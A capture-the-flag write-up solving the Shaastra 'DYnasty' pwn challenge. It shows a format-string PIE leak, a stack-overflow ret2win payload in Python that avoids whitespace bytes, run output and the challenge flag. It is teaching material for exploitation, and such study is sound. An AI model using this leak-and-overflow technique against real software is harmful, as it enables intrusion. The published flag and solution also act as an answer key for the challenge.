# Shaastra CTF Writeup — DYnasty

> **Event:** Shaastra CTF Prelims Round 2  
> **Date solved:** 18 December 2026  
> **Challenge:** pwn / DYnasty (320 pts)  
> **Service:** `nc 34.100.195.217 5000`  
> **Flag:** `Shaastra{th3_n0rth_r3m3mb3rs_3v3ry_r3turn_4ddr3ss}`

## Challenge description (as given)

> An old-guard gatekeeper stands between you and the DYnasty vault. It echoes back who you claim to be, asks for one more word, and refuses to hand over anything else—and this time, there's no source code to hold your hand.
>
> Download the attached binary (`DYnasty`) to analyze it locally, then exploit the live service to get the flag: `nc 34.100.195.217 5000`
>
> Flag format: `Shaastra{...}`

## Step 1 — Identify the binary

```bash
file DYnasty
strings -a DYnasty
```

```text
DYnasty: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV),
         dynamically linked, not stripped
cat D_A_flag.txt
Enter input: 
Enter input again: 
```

It is a PIE binary with only `printf`/`scanf`/`putchar`/`system` imports
(`__isoc23_scanf@GLIBC_2.38`). It is not stripped, so the symbols `_Z2pfv`
(`p()`), `_Z4vulnv` (`vuln()`), and `main` are visible. Protections:
no stack canary (`__stack_chk_fail` is absent), NX enabled
(`GNU_STACK` is `rw-`), and partial RELRO. The string `cat D_A_flag.txt`
is the payload of the hidden helper `p()` — jumping there runs
`system("cat D_A_flag.txt")`.

## Step 2 — Reverse `vuln()` and `p()`

Disassembly (`objdump -d -M intel DYnasty`), PIE offsets:

```c
void p() {                          // 0x1169
    system("cat D_A_flag.txt");     // string at 0x2004
}

void vuln() {                       // 0x117f
    char buf[0x40];                 // [rbp-0x40]
    printf("Enter input: ");
    scanf("%s", buf);               // 0x2023 = "%s"
    printf(buf);                    // <-- format string bug: buf is the format
    putchar('\n');
    printf("Enter input again: ");
    scanf("%s", buf);               // <-- unbounded: stack overflow
}
```

Two bugs in one function:

1. **Format string** (`printf(buf)`): send `%N$p` to leak stack qwords.
2. **Stack overflow** (second `scanf("%s", buf)` with a 0x40-byte buffer):
   offset to saved RIP is `0x40 (buf) + 8 (saved RBP) = 0x48`.

There is no `puts`/`gets` echo after the second read, and no canary check
visible — only the two `scanf`s, so a classic ret2win works once PIE is known.

## Step 3 — Leak PIE with `%15$p`

The saved return address into `main` (after `call vuln`, at PIE offset
`0x120c`: `mov eax,0`) sits at stack position 15 for the first `printf`:

```bash
$ nc 34.100.195.217 5000
Enter input: %15$p
0x5d4f20ed420c
Enter input again:
```

`PIE_base = leak - 0x120c`. Targets:

```text
p()          = base + 0x1169
ret gadget   = base + 0x101a   # 'ret' in _init tail, for stack alignment before system()
```

## Step 4 — The whitespace trap (and the fix)

A naive payload fails with empty output. The second `scanf("%s", ...)` stops
at **whitespace bytes** (`09 0a 0b 0c 0d 20`). PIE addresses routinely contain
them — e.g. for base `0x5d4c210d1000`:

```text
ret = 0x5d4c210d201a -> bytes 1a 20 0d 21 ...   (' ' and CR truncate the %s read)
p   = 0x5d4c210d2169 -> bytes 69 21 0d 21 ...
```

`scanf` stops at the `0x20`, so saved RIP gets only a partial overwrite and
the process crashes silently. Fix: reconnect (each connection gets a fresh
PIE base), leak again, and **only send the payload when neither address
contains a whitespace byte**. `exploit2.py` loops this check (typically
succeeds within a couple of tries):

```python
WS = {0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x20}
def clean(addr):
    return all(b not in WS for b in struct.pack('<Q', addr))

# ... leak ...
if clean(p_func) and clean(ret):
    payload = b'A'*0x40 + b'B'*8 + struct.pack('<Q', ret) + struct.pack('<Q', p_func)
    s.sendall(payload + b'\n')
```

Note the `B*8` fills the saved-RBP slot; the single `ret` gadget before `p()`
keeps `rsp` 16-byte aligned for `system()`'s SSE code paths. NUL bytes in the
address are fine — `scanf` %s stores them as ordinary non-whitespace input.

## Step 5 — Exploit run

```text
attempt 1: leak=0x5d4f20ed420c base=0x5d4f20ed3000 clean=False
attempt 2: leak=0x5f77e930020c base=0x5f77e92ff000 clean=True
FINAL: b'Shaastra{th3_n0rth_r3m3mb3rs_3v3ry_r3turn_4ddr3ss}\n'
```

Flag submitted on the platform: `Flag successfully submitted!`.

## Dead ends

- Sending the overflow on the first clean-looking leak without checking the
  address bytes: `scanf %s` silently truncates at `0x20`/`0x0d` inside the
  addresses (empty output, no crash message — the socket just closes).
- Trying to use the format string twice, or leaking with `%15$p` on the
  second read: the second `scanf` input is never printed, so the leak must
  happen on the first `printf(buf)`.

## Flag

```text
Shaastra{th3_n0rth_r3m3mb3rs_3v3ry_r3turn_4ddr3ss}
```
